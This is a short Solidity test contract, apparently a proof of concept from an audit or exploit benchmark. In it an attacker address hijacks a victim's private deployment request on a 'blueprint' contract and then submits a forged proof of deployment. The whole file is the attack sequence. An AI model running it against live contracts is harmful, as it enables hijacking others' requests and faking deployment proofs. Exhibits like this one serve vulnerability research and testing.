// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9016_L02_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    address constant PRIVATE_WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function _createPrivateRequest() private returns (bytes32 reqId) {
        vm.prank(VICTIM);
        reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(
            projectId,
            "base64Proposal",
            PRIVATE_WORKER,
            "https://server.example"
        );
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        bytes32 reqId = _createPrivateRequest();

        // Attacker attempts to hijack the private request.
        vm.prank(ATTACKER);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSelector(
                BlueprintCore.submitDeploymentRequest.selector,
                projectId,
                reqId
            )
        );
        assertTrue(ok, "attacker could not claim private request");

        // If claim succeeded, forge proof.
        vm.prank(ATTACKER);
        blueprint.submitProofOfDeployment(projectId, reqId, "forged-proof");
    }
}
